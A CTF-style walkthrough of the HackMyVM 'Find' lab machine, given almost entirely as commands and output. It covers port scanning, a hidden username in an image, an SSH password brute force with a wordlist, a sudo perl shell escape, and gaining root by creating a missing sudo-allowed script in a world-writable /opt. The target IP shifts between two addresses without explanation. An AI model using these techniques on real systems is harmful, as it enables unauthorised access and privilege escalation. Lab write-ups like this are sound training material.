---
date: 2025-02-25T20:34:10+08:00
title : 'HackMyVM-Find'
categories:
  - Target Machine
tags:
  - hackmyvm
---

```text
$ nmap -sVC -O 192.168.190.53 -p 22,80 -o nmapscan/nmap_tcp

PORT   STATE SERVICE VERSION
22/tcp open  ssh     OpenSSH 7.9p1 Debian 10+deb10u2 (protocol 2.0)
| ssh-hostkey:
|   2048 6e:f7:90:04:84:0d:cd:1e:5d:2e:da:b1:51:d9:bf:57 (RSA)
|   256 39:5a:66:38:f7:64:9a:94:dd:bc:b6:fb:f8:e7:3f:87 (ECDSA)
|_  256 8c:26:e7:26:62:77:16:40:fb:b5:cf:a6:1c:e0:f6:9d (ED25519)
80/tcp open  http    Apache httpd 2.4.38 ((Debian))
|_http-server-header: Apache/2.4.38 (Debian)
|_http-title: Apache2 Debian Default Page: It works
MAC Address: 08:00:27:72:EC:A8 (PCS Systemtechnik/Oracle VirtualBox virtual NIC)
Warning: OSScan results may be unreliable because we could not find at least 1 open and 1 closed port
Device type: general purpose|router
Running: Linux 4.X|5.X, MikroTik RouterOS 7.X
OS CPE: cpe:/o:linux:linux_kernel:4 cpe:/o:linux:linux_kernel:5 cpe:/o:mikrotik:routeros:7 cpe:/o:linux:linux_kernel:5.6.3
OS details: Linux 4.15 - 5.19, OpenWrt 21.02 (Linux 5.4), MikroTik RouterOS 7.2 - 7.5 (Linux 5.6.3)
Network Distance: 1 hop
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

$ curl 'http://192.168.190.53/robots.txt'
find user :)

$ gobuster dir -u http://192.168.31.98/ -w /usr/share/wordlists/seclists/Discovery/Web-Content/directory-list-lowercase-2.3-medium.txt --random-agent -b 403,404 -x php,txt,html,zip,jpg
/index.html           (Status: 200) [Size: 10701]
/cat.jpg              (Status: 200) [Size: 35137]
/manual               (Status: 301) [Size: 315] [--> http://192.168.31.98/manual/]
/robots.txt           (Status: 200) [Size: 13]

$ strings cat.jpg
JFIF
@File source: https://commons.wikimedia.org/wiki/File:Cat03.jpg
 , #&')*)
-0-(0%()(
((((((((((((((((((((((((((((((((((((((((((((((((((
2B#Rb
\-P&
...
it\mMBv
>C<;_"!~}|{zyxwvutsrqponmlkjihgfedcba`_^]\[ZYXWVUTSRQPONMLKJ`_dcba`_^]\Uy<XW
VOsrRKPONGk.-,+*)('&%$#"!~}|{zyxwvutsrqponmlkjihgfedcba`_^]\[ZYXWVUTSRQPONML
KJIHGFEDZY^W\[ZYXWPOsSRQPON0Fj-IHAeR


missyred

$ crackmapexec ssh 192.168.31.98 -u missyred -p /usr/share/wordlists/rockyou.txt
SSH         192.168.31.98   22     192.168.31.98    [*] SSH-2.0-OpenSSH_7.9p1 Debian-10+deb10u2
...
SSH         192.168.31.98   22     192.168.31.98    [+] missyred:iloveyou

$ ssh missyred@192.168.31.98
missyred@192.168.31.98's password: iloveyou
missyred@find:~$ id
uid=1001(missyred) gid=1001(missyred) groups=1001(missyred),1002(user)

missyred@find:~$ sudo -l
[sudo] password for missyred:
Matching Defaults entries for missyred on find:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User missyred may run the following commands on find:
    (kings) /usr/bin/perl

missyred@find:~$ sudo -u kings perl -e 'exec "/bin/sh";'
$ bash
kings@find:~$ cat user.txt
f4e690f638c01bd8a19fb1349d40519c
kings@find:~$ id
uid=1002(kings) gid=1006(kings) groups=1006(kings),1005(kingg)

kings@find:~$ sudo -l
Matching Defaults entries for kings on find:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin

User kings may run the following commands on find:
    (ALL) NOPASSWD: /opt/boom/boom.sh
kings@find:~$ ls -la /opt/boom/boom.sh
ls: cannot access '/opt/boom/boom.sh': No such file or directory

kings@find:/opt$ ls -la
total 8
drwxrwxrwx  2 root root 4096 May 11  2022 .
drwxr-xr-x 18 root root 4096 May 11  2022 ..

kings@find:/opt$ mkdir boom
kings@find:/opt$ cd boom/
kings@find:/opt/boom$ echo '/bin/bash' > boom.sh
kings@find:/opt/boom$ chmod +x boom.sh
kings@find:/opt/boom$ sudo ./boom.sh

root@find:/opt/boom# id
uid=0(root) gid=0(root) groups=0(root)

root@find:~# cat root.txt
c8aaf0f3189e000006c305bbfcbeb790
```
